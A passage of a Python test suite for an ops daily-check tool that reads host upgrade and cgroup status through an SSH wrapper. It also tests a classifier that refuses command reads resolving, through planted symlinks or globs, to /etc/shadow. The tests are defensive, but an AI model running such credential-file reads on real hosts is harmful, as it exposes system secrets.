    other's keys. An override lands on whichever answer already owns that key, so a mode still
    overrides exactly one field.
    """
    answers = {
        "upgrade": {
            "Result": "success",
            "ExecMainStatus": "0",
            "ExecMainExitTimestamp": _MEASURED_RAN,
            "StampEpoch": str(int(_MEASURED_STAMP.timestamp())),
            "RebootRequired": "",
            "RebootPkgs": "",
        },
        # A healthy bridge: capped at the unit's own 24/12 GiB, peak at the steady draw, no restart.
        "agentboard": {
            "MemoryMax": str(24 * _GIB),
            "MemoryHigh": str(12 * _GIB),
            "MemoryPeak": str(3645800448),
            "NRestarts": "0",
        },
    }
    for key, value in overrides.items():
        for answer in answers.values():
            if key in answer:
                answer[key] = value
                break
        else:
            raise AssertionError(f"override {key!r} matches no host read -- it would be silently dropped")
    calls = []

    def runner(read):
        calls.append(read)
        which = "agentboard" if ops_daily.AGENTBOARD_UNIT in read.block else "upgrade"
        return "".join(f"{key}={value}\n" for key, value in answers[which].items())

    runner.calls = calls
    return runner


def _upgrade(runner):
    return ops_daily.read_unattended_upgrades(now=_UPGRADE_NOW, runner=runner)


def test_the_measured_host_reading_passes_and_costs_exactly_one_host_read():
    """The true positive: the reading main took off `zcrypto` passes, names when the upgrade ran, and
    reaches the host once -- the four upgrade values and the reboot read travel in the same block."""
    runner = _host_answering()
    check = _upgrade(runner)
    assert check.ok is True, check.value
    assert _report(verdict=[check]).exit_code == 0
    assert "last run 2026-09-06T06:38:58Z" in check.value, check.value
    assert "reboot" not in check.value, check.value
    assert runner.calls == [ops_daily.UPGRADE_READ], runner.calls


def _wrapper_runs(monkeypatch, stdout, *, rc=0, stderr=""):
    """Every `subprocess.run` call recorded and answered with `stdout`, `rc` and `stderr` as `check=True`
    answers them: the route is read, nothing runs."""
    calls = []

    def run(argv, **kwargs):
        calls.append((argv, kwargs))
        if rc and kwargs.get("check"):
            raise subprocess.CalledProcessError(rc, argv, output=stdout, stderr=stderr)
        return subprocess.CompletedProcess(argv, rc, stdout=stdout, stderr=stderr)

    monkeypatch.setattr(ops_daily.subprocess, "run", run)
    return calls


_HOST_RUN_SH = (ops_daily.REPO_ROOT / "infra/scripts/host-run.sh").read_text()


def _assert_the_wrapper_route(call, alias, block):
    """Spelt out rather than compared against `host_run_argv`, which a raw `ssh` argv would carry with it:
    a read past the wrapper is neither judged nor recorded. The `--timeout` is put to the wrapper's own
    test, read from host-run.sh: one it refuses is rc 64 and no read."""
    argv, kwargs = call
    assert tuple(argv[:2]) == (str(ops_daily.REPO_ROOT / "infra/scripts/host-run.sh"), "--timeout"), argv
    assert tuple(argv[3:]) == (alias,), argv
    assert kwargs["input"] == block, kwargs
    assert kwargs["check"] is True, kwargs
    test = re.search(r'^\{ \[\[ "\$secs" =~ (\S+) \]\] && \[ "\$secs" -le "\$MAX_TIMEOUT" \]; \}', _HOST_RUN_SH, re.M)
    top = re.search(r"^MAX_TIMEOUT=([0-9]+)$", _HOST_RUN_SH, re.M)
    assert test and top, "host-run.sh's --timeout test moved; read it again"
    assert re.fullmatch(test.group(1), argv[2]) and int(argv[2]) <= int(top.group(1)), (argv, test.group(0), top.group(0))
    assert kwargs["timeout"] > int(argv[2]), (argv, kwargs)


def test_the_judge_admits_every_block_ops_daily_hands_the_wrapper(monkeypatch):
    """The route cases fake `subprocess.run`, so they pass whether or not the judge would refuse a block:
    here the real judge reads each fixed block on its alias, and the resolver's block over every read-safe
    root on every alias the classifier can hand it. The judge is pure; nothing reaches a host."""
    aliases = host_run_sh.fleet_ssh_aliases((ops_daily.REPO_ROOT / "docs/reference/fleet.md").read_text())
    names = set(aliases) | set(aliases.values()) | {ops_daily.host_label(h) for h in aliases}
    handed = {ops_daily.ssh_alias(name) for name in names}
    assert handed == set(aliases.values()), handed
    roots = ops_daily._READ_SAFE_DIRS + ops_daily._READ_SAFE_FILES
    calls = _wrapper_runs(monkeypatch, "/var/log/syslog\n")
    for alias in sorted(handed):
        for root in roots:
            ops_daily.host_resolve(alias, [root])
    assert len(calls) == len(handed) * len(roots), calls
    sent = [(read.alias, read.block) for read in (ops_daily.AGENTBOARD_READ, ops_daily.UPGRADE_READ)]
    sent += [(argv[-1], kwargs["input"]) for argv, kwargs in calls]
    refused = [(alias, block, host_run_sh.judge_block(block, alias, aliases)) for alias, block in sent]
    assert [r for r in refused if r[2] is not None] == [], refused


def test_a_refusal_the_wrapper_names_on_stderr_reaches_the_rows_value(monkeypatch):
    """A refusal's rule and a record failure travel on the wrapper's stderr; dropped, the row reads an exit
    number a reader cannot act on."""
    line = "host-run: REFUSED (secrets) — cat would read a credential file; the owner's line\n"
    _wrapper_runs(monkeypatch, "", rc=65, stderr=line)
    check = ops_daily.read_unattended_upgrades(now=_UPGRADE_NOW, runner=ops_daily.host_read)
    assert check.value.startswith("unreadable: "), check.value
    assert "exit status 65" in check.value and line.strip() in check.value, check.value
    assert _report(verdict=[check]).exit_code == 2


@pytest.mark.parametrize(
    ("reader", "alias", "read"),
    [
        (lambda runner: ops_daily.read_unattended_upgrades(now=_UPGRADE_NOW, runner=runner), "zcrypto", "UPGRADE_READ"),
        (lambda runner: ops_daily.read_agentboard_cgroup(runner=runner), "hp", "AGENTBOARD_READ"),
    ],
    ids=["upgrade", "agentboard"],
)
def test_each_host_check_reads_through_the_wrapper_with_its_block_on_stdin(monkeypatch, reader, alias, read):
    """The live runner hands the wrapper the alias and the block, and the row names that route."""
    block = getattr(ops_daily, read).block
    calls = _wrapper_runs(monkeypatch, _host_answering()(getattr(ops_daily, read)))
    check = reader(ops_daily.host_read)
    assert not check.value.startswith("unreadable"), check.value
    (call,) = calls
    _assert_the_wrapper_route(call, alias, block)
    assert check.expr.startswith(f"infra/scripts/host-run.sh --timeout {call[0][2]} {alias} <<< "), check.expr


@pytest.mark.parametrize("result", ["exit-code", "timeout", "signal"])
def test_a_result_other_than_success_is_attention(result):
    """`Result` is read as a value, not as a presence: any non-`success` word systemd records fails."""
    check = _upgrade(_host_answering(Result=result))
    assert check.ok is False, check.value
    assert _report(verdict=[check]).exit_code == 1


def test_a_non_zero_exec_status_fails_even_beside_a_result_that_reads_success():
    """Both fields are read, never one: a check resting on `Result` alone passes a run whose recorded
    exit status is non-zero."""
    check = _upgrade(_host_answering(ExecMainStatus="1"))
    assert check.ok is False, check.value
    assert "Result=success" in check.value, check.value
    assert _report(verdict=[check]).exit_code == 1


def test_a_stamp_older_than_the_bound_fails_where_the_unit_fields_still_read_healthy():
    """A timer that stopped firing leaves `Result` and `ExecMainStatus` frozen at their last healthy
    values, so the stamp's age is the only reading that catches it -- and it is the one that reads."""
    stale = _UPGRADE_NOW - (ops_daily.UPGRADE_STALE_AFTER + timedelta(hours=1))
    check = _upgrade(_host_answering(StampEpoch=str(int(stale.timestamp()))))
    assert check.ok is False, check.value
    assert "Result=success, ExecMainStatus=0" in check.value, check.value
    assert _report(verdict=[check]).exit_code == 1


@pytest.mark.parametrize(("past_bound", "ok"), [(-timedelta(minutes=1), True), (timedelta(minutes=1), False)])
def test_the_staleness_bound_is_two_days_on_both_of_its_sides(past_bound, ok):
    """A minute inside two days passes and a minute outside fails. Two days is the decided value, not
    a value read back out of the code: the stamps under `/var/lib/apt/periodic/` were measured about
    a day apart, so a bound narrowed to one would report that normal spread as a stopped timer."""
    stamp = _UPGRADE_NOW - (timedelta(days=2) + past_bound)
    check = _upgrade(_host_answering(StampEpoch=str(int(stamp.timestamp()))))
    assert check.ok is ok, check.value


# Spelt out rather than read from `UPGRADE_STAMP`, which a swap would carry with it -- the same
# reason the bound above is the literal `timedelta(days=2)`.
_UPGRADE_STAMP = "/var/lib/apt/periodic/unattended-upgrades-stamp"


def test_the_staleness_arm_reads_the_stamp_the_upgrade_itself_writes():
    """`update-stamp` in the same directory is touched by the download half on days no upgrade ran, so
    an arm pointed there would read fresh on exactly the stopped-timer host it exists to catch."""
    assert ops_daily.UPGRADE_STAMP == _UPGRADE_STAMP, ops_daily.UPGRADE_STAMP
    assert f"stat -c %Y {_UPGRADE_STAMP} " in ops_daily.UPGRADE_READ.block, ops_daily.UPGRADE_READ


def test_no_field_the_upgrade_reader_reads_is_dropped_from_the_block():
    """`RebootRequired` and `RebootPkgs` are read with `fields.get(...)`, so dropping either costs
    narration and no verdict: the row still reads PASS. The four read with `fields[...]` raise
    KeyError, which `_UNREACHABLE` turns into an `unreadable` row.
    """
    body = ops_daily.UPGRADE_READ.block
    assert " -p Result -p ExecMainStatus -p ExecMainExitTimestamp;" in body, body
    for echoed in ("StampEpoch", "RebootRequired", "RebootPkgs"):
        assert f'echo "{echoed}=' in body, (echoed, body)


def test_an_empty_exit_timestamp_after_a_reboot_is_a_reading_and_the_stamp_decides():
    check = _upgrade(_host_answering(ExecMainExitTimestamp=""))
    assert not check.value.startswith("unreadable"), check.value
    assert "no exit recorded" in check.value, check.value
    assert check.ok is True, check.value
    assert _report(verdict=[check]).exit_code == 0


def test_an_empty_exit_timestamp_beside_a_stale_stamp_is_attention():
    stale = _UPGRADE_NOW - (ops_daily.UPGRADE_STALE_AFTER + timedelta(hours=1))
    check = _upgrade(_host_answering(ExecMainExitTimestamp="", StampEpoch=str(int(stale.timestamp()))))
    assert "no exit recorded" in check.value, check.value
    assert check.ok is False, check.value
    assert _report(verdict=[check]).exit_code == 1


@pytest.mark.parametrize("result", ["exit-code", "resources", "start-limit-hit"])
def test_an_empty_exit_timestamp_beside_a_failed_result_is_attention(result):
    check = _upgrade(_host_answering(ExecMainExitTimestamp="", Result=result))
    assert "no exit recorded" in check.value, check.value
    assert check.ok is False, check.value
    assert _report(verdict=[check]).exit_code == 1


def test_a_unit_that_never_ran_is_unreadable_rather_than_the_pass_its_two_fields_alone_would_give():
    """`Result=success` and `ExecMainStatus=0` are what systemd reports for a unit that has NEVER run,
    with `ExecMainExitTimestamp` empty and no stamp written -- so those two fields alone cannot pass a
    host whose upgrade has never happened."""
    check = _upgrade(_host_answering(ExecMainExitTimestamp="", StampEpoch=""))
    assert check.value.startswith("unreadable: "), check.value
    assert _report(verdict=[check]).exit_code == 2


def test_an_exit_timestamp_present_but_unparseable_stays_unreadable():
    check = _upgrade(_host_answering(ExecMainExitTimestamp="n/a"))
    assert check.value.startswith("unreadable: "), check.value
    assert _report(verdict=[check]).exit_code == 2


def test_an_exit_timestamp_absent_from_the_answer_stays_unreadable():
    answer = _host_answering()(ops_daily.UPGRADE_READ)
    kept = "".join(f"{line}\n" for line in answer.splitlines() if not line.startswith("ExecMainExitTimestamp="))
    check = ops_daily.read_unattended_upgrades(now=_UPGRADE_NOW, runner=lambda read: kept)
    assert check.value.startswith("unreadable: "), check.value
    assert _report(verdict=[check]).exit_code == 2


@pytest.mark.parametrize(
    "failure",
    [
        subprocess.CalledProcessError(65, "host-run.sh"),
        subprocess.CalledProcessError(124, "host-run.sh"),
        subprocess.CalledProcessError(255, "host-run.sh"),
        subprocess.TimeoutExpired("host-run.sh", 60),
        OSError("host-run.sh: no such file"),
    ],
    ids=["refused", "wrapper timeout", "ssh failed", "timeout", "no wrapper"],
)
def test_a_host_the_pass_could_not_reach_is_unreadable_never_a_failed_patch(failure):
    """Every way the live runner can fail is exit 2, the code for a source that could not be read: a
    FAIL here would blame the host's patching for a dropped connection."""

    def runner(read):
        raise failure

    check = ops_daily.read_unattended_upgrades(now=_UPGRADE_NOW, runner=runner)
    assert check.value.startswith("unreadable: "), check.value
    assert _report(verdict=[check]).exit_code == 2


def test_a_pending_reboot_names_its_packages_and_moves_no_verdict():
    """`node_reboot_required` already carries the flag; this line carries the WHY an operator picking
    an attended window wants. A pending reboot is not a failed upgrade, so `ok` and the exit code are
    the ones a host with no flag gets -- conflated, the check would read attention every day between a
    kernel patch and its window and bury the failed patch it exists to surface."""
    check = _upgrade(_host_answering(RebootRequired="yes", RebootPkgs="linux-image-6.1.0-40-amd64 linux-base "))
    assert "reboot pending: linux-image-6.1.0-40-amd64 linux-base" in check.value, check.value
    # The exit code first, because it is the surface the conflation would move: a pass reading
    # attention is what an operator sees, and `ok` is only how it got there.
    assert _report(verdict=[check]).exit_code == 0, check.value
    assert check.ok is True, check.value


def test_a_flag_without_its_package_list_is_a_reported_state_never_an_error():
    """A missing `.pkgs` beside a set flag is reported as the state it is, not as an unreadable source
    and not as a failure."""
    check = _upgrade(_host_answering(RebootRequired="yes"))
    assert "reboot pending: flag set, packages unknown" in check.value, check.value
    assert not check.value.startswith("unreadable: "), check.value
    assert _report(verdict=[check]).exit_code == 0, check.value
    assert check.ok is True, check.value


def test_the_runner_is_keyword_only_and_carries_no_live_default():
    """No default a test can take silently: one that forgets its runner fails instead of reaching the
    live host."""
    runner = inspect.signature(ops_daily.read_unattended_upgrades).parameters["runner"]
    assert runner.kind is inspect.Parameter.KEYWORD_ONLY, runner.kind
    assert runner.default is inspect.Parameter.empty, runner.default
    with pytest.raises(TypeError):
        ops_daily.read_unattended_upgrades(now=_UPGRADE_NOW)


def test_the_upgrade_check_reaches_the_verdict_the_pass_prints(monkeypatch, capsys):
    """The reader is wired into the report `main` prints: a check nothing appends reports nothing."""
    monkeypatch.setattr(ops_daily.grafana_auth, "vault_var", lambda name, vault_file: "tok")
    monkeypatch.setattr(ops_daily, "read_alerts", lambda *a, **k: ops_daily.AlertsRead())
    monkeypatch.setattr(ops_daily, "read_logs", lambda *a, **k: ops_daily.LogsRead())
    monkeypatch.setattr(ops_daily, "read_deadmen", lambda *a, **k: ops_daily.DeadmenRead(via_prometheus=0.0))
    monkeypatch.setattr(ops_daily, "read_verdict", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_deploys", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_reminders", lambda *a, **k: ops_daily.RemindersRead())
    # `main` reads the real clock, so the stamp is answered against it: pinned to the measurement's
    # date this assertion would flip from PASS to FAIL two days after that date and stay there.
    fresh = _host_answering(StampEpoch=str(int(datetime.now(timezone.utc).timestamp())))
    monkeypatch.setattr(ops_daily, "host_read", fresh)
    monkeypatch.setattr(ops_daily, "soak_run", _soak_answering(_a_current_soak_payload()))
    assert ops_daily.main(["report"]) == 0
    assert f"- PASS {ops_daily.UPGRADE_CHECK}: Result=success" in capsys.readouterr().out


# --- T0172: a content read's operands are resolved ON THE HOST before the answer is autonomous ---------------


def _resolving(mapping=None, *, raises=None):
    """A resolver answering what each operand really names on the host, and recording its calls.

    Each mode answers differently: no mapping resolves every operand to itself; a mapped operand
    answers the paths it is mapped to -- none of them, one, or the several a glob expands to; and
    `raises` answers no path at all, the way an unreachable host does.
    """
    calls = []

    def resolve(host, operands):
        calls.append((host, list(operands)))
        if raises is not None:
            raise raises
        return [path for operand in operands for path in (mapping or {}).get(operand, [operand])]

    resolve.calls = calls
    return resolve


# `/var/log/filelink` stands for a planted link -- the shape no autonomous command can create and
# every content head reads through, spelled safe and landing on a secret.
_LINKED_READ = "cat /var/log/filelink"


def test_an_operand_resolving_outside_every_safe_root_is_prepared():
    """A spelled-safe operand the host resolves to `/etc/shadow` is PREPARED, and the same command
    under the identity resolver is AUTONOMOUS -- so the refusal is the resolution's."""
    shadow = _resolving({"/var/log/filelink": ["/etc/shadow"]})
    assert ops_daily.classify_action(_LINKED_READ, host="ops", resolve=shadow) is ops_daily.Tier.PREPARED
    assert ops_daily.classify_action(_LINKED_READ, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_the_resolution_is_asked_of_the_host_the_read_lands_on():
    """An `ssh <host>` retargets the read, so the resolution follows it: asking the caller's host
    would resolve the operand on a filesystem the read never touches."""
    resolve = _resolving()
    ops_daily.classify_action(f"ssh nas {_LINKED_READ}", host="ops", resolve=resolve)
    assert resolve.calls == [("nas", ["/var/log/filelink"])], resolve.calls


def test_an_operand_resolving_into_a_different_safe_root_stays_autonomous():
    """What is checked is the resolved path against the same predicate, never that it equals the
    spelled one: `/var/log/x` landing in `/var/lib/zcrypto-ops/` is still a read-safe read."""
    resolve = _resolving({"/var/log/x": ["/var/lib/zcrypto-ops/x"]})
    assert ops_daily.classify_action("cat /var/log/x", host="ops", resolve=resolve) is ops_daily.Tier.AUTONOMOUS


def test_a_glob_expanding_onto_one_linked_out_file_is_prepared():
    """A glob is expanded by the host, so one operand answers several paths and every one is checked
    -- a safe expansion beside a linked-out one must not average out to safe."""
    safe = _resolving({"/var/log/*": ["/var/log/syslog", "/var/log/daemon.log"]})
    linked = _resolving({"/var/log/*": ["/var/log/syslog", "/etc/shadow"]})
    assert ops_daily.classify_action("grep -r X /var/log/*", host="ops", resolve=safe) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action("grep -r X /var/log/*", host="ops", resolve=linked) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "raises",
    [
        subprocess.CalledProcessError(255, "ssh"),
        subprocess.TimeoutExpired("ssh", 30),
        OSError("no route to host"),
    ],
)
def test_a_resolver_that_raises_is_prepared_never_an_exception_out_of_classify(raises):
    """A host that could not be reached has not said the read is safe, and the classifier answers a
    tier rather than raising -- the daily pass reads an unclassifiable step as prepared."""
    resolve = _resolving(raises=raises)
    assert ops_daily.classify_action(_LINKED_READ, host="ops", resolve=resolve) is ops_daily.Tier.PREPARED


def test_an_operand_the_host_resolves_to_nothing_is_prepared():
    """A safe-root check over an empty list is vacuously true, so a resolver answering no path for an
    operand is refused rather than passed."""
    resolve = _resolving({"/var/log/absent": []})
    assert ops_daily.classify_action("cat /var/log/absent", host="ops", resolve=resolve) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize("cmd", ["cat /var/log/a /var/log/b", "grep -r X /var/log/a /var/log/b"])
def test_a_resolver_answering_a_strict_subset_of_the_operands_is_prepared(cmd):
    """Two glob-free operands answered with one path is below the floor, so it is refused rather than
    read as clean over the one it answered; both spelled operands are safe either way."""
    subset = _resolving({"/var/log/b": []})
    assert ops_daily.classify_action(cmd, host="ops", resolve=subset) is ops_daily.Tier.PREPARED, cmd
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_without_a_host_a_content_read_naming_a_file_is_prepared():
    """No host is no filesystem to resolve on, so the spelled path is all there is -- and the spelled
    path is exactly the guarantee T0172 showed to be weaker than its name implies."""
    assert ops_daily.classify_action("cat /var/log/syslog", resolve=_identity) is ops_daily.Tier.PREPARED
    assert ops_daily.classify_action("cat /var/log/syslog", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        # The conscious drop T0172 records: `ls` lists NAMES, never bytes, and sits outside the
        # content heads by design -- so nothing about it is resolved.
        "ls -R /var/log/",
        "stat -c %a /opt/zcrypto-capture/logship-secrets.env",
        "systemctl show zcrypto-capture -p ActiveState",
        # A filter stage's grep takes no file operand: what it reads is the stage before it.
        "sudo docker logs grafana-alloy --since 1h 2>&1 | grep -iE 'collector|error'",
    ],
)
def test_nothing_but_a_first_stage_content_head_costs_a_resolution(cmd):
    """The resolver is an ssh per classify, so it is asked only where the safe-root model applies.
    Each of these stays AUTONOMOUS, so the empty call list is the head's and not a refusal."""
    resolve = _resolving()
    assert ops_daily.classify_action(cmd, host="ops", resolve=resolve) is ops_daily.Tier.AUTONOMOUS, cmd
    assert resolve.calls == [], resolve.calls


def test_the_resolver_is_keyword_only_and_carries_no_live_default():
    """No default a caller can take silently: one that forgets its resolver fails instead of reaching
    the host -- the seam `read_unattended_upgrades` already takes its runner through."""
    resolve = inspect.signature(ops_daily.classify_action).parameters["resolve"]
    assert resolve.kind is inspect.Parameter.KEYWORD_ONLY, resolve.kind
    assert resolve.default is inspect.Parameter.empty, resolve.default
    with pytest.raises(TypeError):
        ops_daily.classify_action("cat /var/log/syslog", host="ops")


def test_the_live_resolver_follows_links_batched_through_the_wrapper(monkeypatch):
    """Spelt out rather than compared against a constant the resolver builds: without `-f` this reads
    one link hop instead of the final target, and a quoted operand would stop the host's shell
    expanding the glob."""
    calls = _wrapper_runs(monkeypatch, "/etc/shadow\n/var/log/syslog\n/var/log/daemon.log\n")
    resolved = ops_daily.host_resolve("hp", ["/var/log/filelink", "/var/log/*"])
    assert resolved == ["/etc/shadow", "/var/log/syslog", "/var/log/daemon.log"], resolved
    (call,) = calls
    _assert_the_wrapper_route(call, "hp", "readlink -f -- /var/log/filelink /var/log/*")


def test_the_classify_subcommand_resolves_through_the_live_resolver(monkeypatch):
    """The CLI is where the seam meets the host: a branch that forgot to pass it would answer
    autonomous off the spelled path alone. The host it hands over is the wrapper's ssh alias."""
    resolve = _resolving({"/var/log/filelink": ["/etc/shadow"]})
    monkeypatch.setattr(ops_daily, "host_resolve", resolve)
    assert ops_daily.main(["classify", "--host", "ops", _LINKED_READ]) == 3
    assert resolve.calls == [("hp", ["/var/log/filelink"])], resolve.calls


def test_the_runbook_corpus_reads_identically_under_the_identity_resolver():
    """The true positive for the whole change: with every operand resolving to itself, the reads the
    runbooks really run are as autonomous as they were before any resolution existed."""
    reads = [c for c in _runbook_commands() if not _destructive(c)]
    print(f"read-only runbook commands classified: {len(reads)}")
    autonomous = [
        c for c in reads if ops_daily.classify_action(f"`{c}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    ]
    assert len(autonomous) / len(reads) >= 0.70, (
        f"only {len(autonomous)}/{len(reads)} read-only diagnostics classify autonomous under identity"
    )
    for cmd in (
        "cat /var/lib/zcrypto-ops/.verified-replay-watermark",
        "grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml",
    ):
        assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


_SHIM = Path(__file__).resolve().parents[1] / "infra" / "scripts" / "ops-daily.py"
_STUB_EXIT = 7
_STUB = f"""import json
import sys

# The shim registers the module under `ops_daily` BEFORE it execs it, so this body can already find
# itself there; without that registration the name resolves to nothing.
_SELF_REGISTERED = getattr(sys.modules.get("ops_daily"), "__dict__", None) is globals()


def main(argv):
    print(json.dumps(dict(argv=argv, registered=_SELF_REGISTERED)))
    return {_STUB_EXIT}
"""


def _run_shim(tmp_path: Path, *args: str) -> subprocess.CompletedProcess[str]:
    """The shim run as the operator runs it, over a stub `ops_daily.py` that reports its argv and
    what the shim had registered, and returns a code no default path produces."""
    (tmp_path / "ops-daily.py").write_text(_SHIM.read_text(encoding="utf-8"), encoding="utf-8")
    (tmp_path / "ops_daily.py").write_text(_STUB, encoding="utf-8")
    return subprocess.run([sys.executable, str(tmp_path / "ops-daily.py"), *args], capture_output=True, text=True, cwd=tmp_path)


def test_the_shim_registers_the_module_it_loads_under_the_name_ops_daily(tmp_path):
    done = _run_shim(tmp_path)
    assert json.loads(done.stdout)["registered"] is True, (done.stdout, done.stderr)


def test_the_shim_forwards_its_arguments_verbatim(tmp_path):
    argv = ["--host", "ops", "--", "-x", "a b"]
    done = _run_shim(tmp_path, *argv)
    assert json.loads(done.stdout)["argv"] == argv, (done.stdout, done.stderr)


def test_the_shim_exits_with_what_main_returns(tmp_path):
    done = _run_shim(tmp_path)
    assert done.returncode == _STUB_EXIT, (done.returncode, done.stderr)


# --- the agentboard cgroup read: the source `zcrypto-fleet-daemon-restarted` lacks ------------------


def test_the_cgroup_check_reaches_the_verdict_the_pass_prints(monkeypatch, capsys):
    """The cgroup row reaches the report `main` prints -- nothing else in this file drives that wiring."""
    monkeypatch.setattr(ops_daily.grafana_auth, "vault_var", lambda name, vault_file: "tok")
    monkeypatch.setattr(ops_daily, "read_alerts", lambda *a, **k: ops_daily.AlertsRead())
    monkeypatch.setattr(ops_daily, "read_logs", lambda *a, **k: ops_daily.LogsRead())
    monkeypatch.setattr(ops_daily, "read_deadmen", lambda *a, **k: ops_daily.DeadmenRead(via_prometheus=0.0))
    monkeypatch.setattr(ops_daily, "read_verdict", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_deploys", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_reminders", lambda *a, **k: ops_daily.RemindersRead())
    fresh = _host_answering(StampEpoch=str(int(datetime.now(timezone.utc).timestamp())))
    monkeypatch.setattr(ops_daily, "host_read", fresh)
    monkeypatch.setattr(ops_daily, "soak_run", _soak_answering(_a_current_soak_payload()))
    assert ops_daily.main(["report"]) == 0
    assert f"- PASS {ops_daily.AGENTBOARD_CHECK}: MemoryMax=24.0 GiB" in capsys.readouterr().out


def test_an_uncapped_bridge_moves_the_pass_to_attention(monkeypatch, capsys):
    """The wiring proved in the direction that matters: an uncapped cgroup must reach `exit_code`,
    not merely be appended somewhere the verdict never reads."""
    monkeypatch.setattr(ops_daily.grafana_auth, "vault_var", lambda name, vault_file: "tok")
    monkeypatch.setattr(ops_daily, "read_alerts", lambda *a, **k: ops_daily.AlertsRead())
    monkeypatch.setattr(ops_daily, "read_logs", lambda *a, **k: ops_daily.LogsRead())
    monkeypatch.setattr(ops_daily, "read_deadmen", lambda *a, **k: ops_daily.DeadmenRead(via_prometheus=0.0))
    monkeypatch.setattr(ops_daily, "read_verdict", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_deploys", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_reminders", lambda *a, **k: ops_daily.RemindersRead())
    uncapped = _host_answering(StampEpoch=str(int(datetime.now(timezone.utc).timestamp())), MemoryMax="infinity")
    monkeypatch.setattr(ops_daily, "host_read", uncapped)
    monkeypatch.setattr(ops_daily, "soak_run", _soak_answering(_a_current_soak_payload()))
    assert ops_daily.main(["report"]) == 1
    assert "UNCAPPED" in capsys.readouterr().out


def test_a_capped_and_quiet_bridge_passes():
    check = ops_daily.read_agentboard_cgroup(runner=_host_answering())
    assert check.ok, check.value
    assert "MemoryMax=24.0 GiB" in check.value and "NRestarts=0" in check.value


def test_an_uncapped_cgroup_is_the_only_condition_that_sets_the_verdict():
    """`MemoryMax=infinity` is the 2026-09-15 state exactly: a runaway reached 58.4 GiB inside this
    cgroup and the kernel took a global oom-kill. It alone decides `ok` because it alone is
    actionable AND clears when acted on -- a merged cap that was never converged reads here."""
    check = ops_daily.read_agentboard_cgroup(runner=_host_answering(MemoryMax="infinity"))
    assert not check.ok
    assert "UNCAPPED" in check.value


def test_a_peak_that_reached_memoryhigh_is_narrated_but_does_not_fail_the_pass():
    """Throttling is the cap WORKING. It is also cumulative since the unit was last started, so
    faulting on it would hold the pass at attention every day until someone restarted the bridge by
    hand -- the trap `read_unattended_upgrades` already avoids with a pending reboot."""
    check = ops_daily.read_agentboard_cgroup(runner=_host_answering(MemoryPeak=str(13 * _GIB)))
    assert check.ok, check.value
    assert "throttled" in check.value and "13.0 GiB" in check.value


def test_a_peak_above_memorymax_predates_the_cap_and_the_row_says_so():
    check = ops_daily.read_agentboard_cgroup(runner=_host_answering(MemoryPeak="64159506432"))
    assert check.ok, check.value
    assert "peak 59.8 GiB" in check.value and "under an earlier limit" in check.value, check.value
    assert "throttled" not in check.value, check.value


def test_a_peak_at_memorymax_is_throttling_and_one_byte_over_was_set_under_an_earlier_limit():
    at = ops_daily.read_agentboard_cgroup(runner=_host_answering(MemoryPeak=str(24 * _GIB)))
    assert "throttled" in at.value and "earlier limit" not in at.value, at.value
    over = ops_daily.read_agentboard_cgroup(runner=_host_answering(MemoryPeak=str(24 * _GIB + 1)))
    assert "earlier limit" in over.value and "throttled" not in over.value, over.value


def test_a_restart_is_narrated_because_no_prometheus_series_can_see_it():
    """`zcrypto-fleet-daemon-restarted` cannot watch this unit -- nothing scrapes it -- so this row
    is the only place a restart surfaces. Cumulative, so narrated rather than faulted."""
    check = ops_daily.read_agentboard_cgroup(runner=_host_answering(NRestarts="2"))
    assert check.ok, check.value
    assert "restarted on its own 2x" in check.value


def test_a_stopped_bridge_still_reports_its_cap_rather_than_reading_unreadable():
    """systemd prints `MemoryPeak=[not set]` for a loaded-but-stopped unit. Parsing it as an integer
    would raise, and the raise would be caught as `unreadable` -- hiding whether the cap is there at
    all, on exactly the occasion the bridge is down."""
    check = ops_daily.read_agentboard_cgroup(runner=_host_answering(MemoryPeak="[not set]"))
    assert check.ok, check.value
    assert "peak [not set]" in check.value
    assert not check.value.startswith("unreadable")


def test_a_stopped_AND_uncapped_bridge_still_reports_uncapped():
    runner = _host_answering(MemoryPeak="[not set]")
    runner_uncapped = _host_answering(MemoryPeak="[not set]", MemoryMax="infinity")
    assert ops_daily.read_agentboard_cgroup(runner=runner).ok
    check = ops_daily.read_agentboard_cgroup(runner=runner_uncapped)
    assert not check.ok and "UNCAPPED" in check.value


def test_an_unreachable_host_is_unreadable_and_never_a_verdict_on_the_cap():
    def refuse(read):
        raise OSError("ssh: connect to host hp port 22: Connection refused")

    check = ops_daily.read_agentboard_cgroup(runner=refuse)
    assert not check.ok
    assert check.value.startswith("unreadable:")
    assert "UNCAPPED" not in check.value


def test_the_agentboard_reader_takes_its_runner_and_never_defaults_one():
    runner = inspect.signature(ops_daily.read_agentboard_cgroup).parameters["runner"]
    assert runner.kind is inspect.Parameter.KEYWORD_ONLY and runner.default is inspect.Parameter.empty
    with pytest.raises(TypeError):
        ops_daily.read_agentboard_cgroup()


def test_the_agentboard_block_is_read_only_and_names_the_ops_host():
    """This instrument never acts on a host: `systemctl show` reads properties and nothing else.

    Asked as "one command, no chaining", NOT as "no acting verb appears anywhere" -- the property
    this read wants is `NRestarts`, which carries `restart` as a substring, so a substring ban trips
    on the very name it exists to fetch. A verb only acts when the shell can reach it as a command.
    """
    # The read targets the ops host; which destination that is belongs to the fleet-table pin.
    assert ops_daily.AGENTBOARD_READ.alias == ops_daily.ssh_alias("ops")
    body = ops_daily.AGENTBOARD_READ.block
    assert body.startswith("systemctl show "), body
    # Both LITERALS: the block is built by joining AGENTBOARD_PROPERTIES, so parsing the `-p` names back
    # out and comparing them to that tuple is a set equal to itself -- it passes under any change that
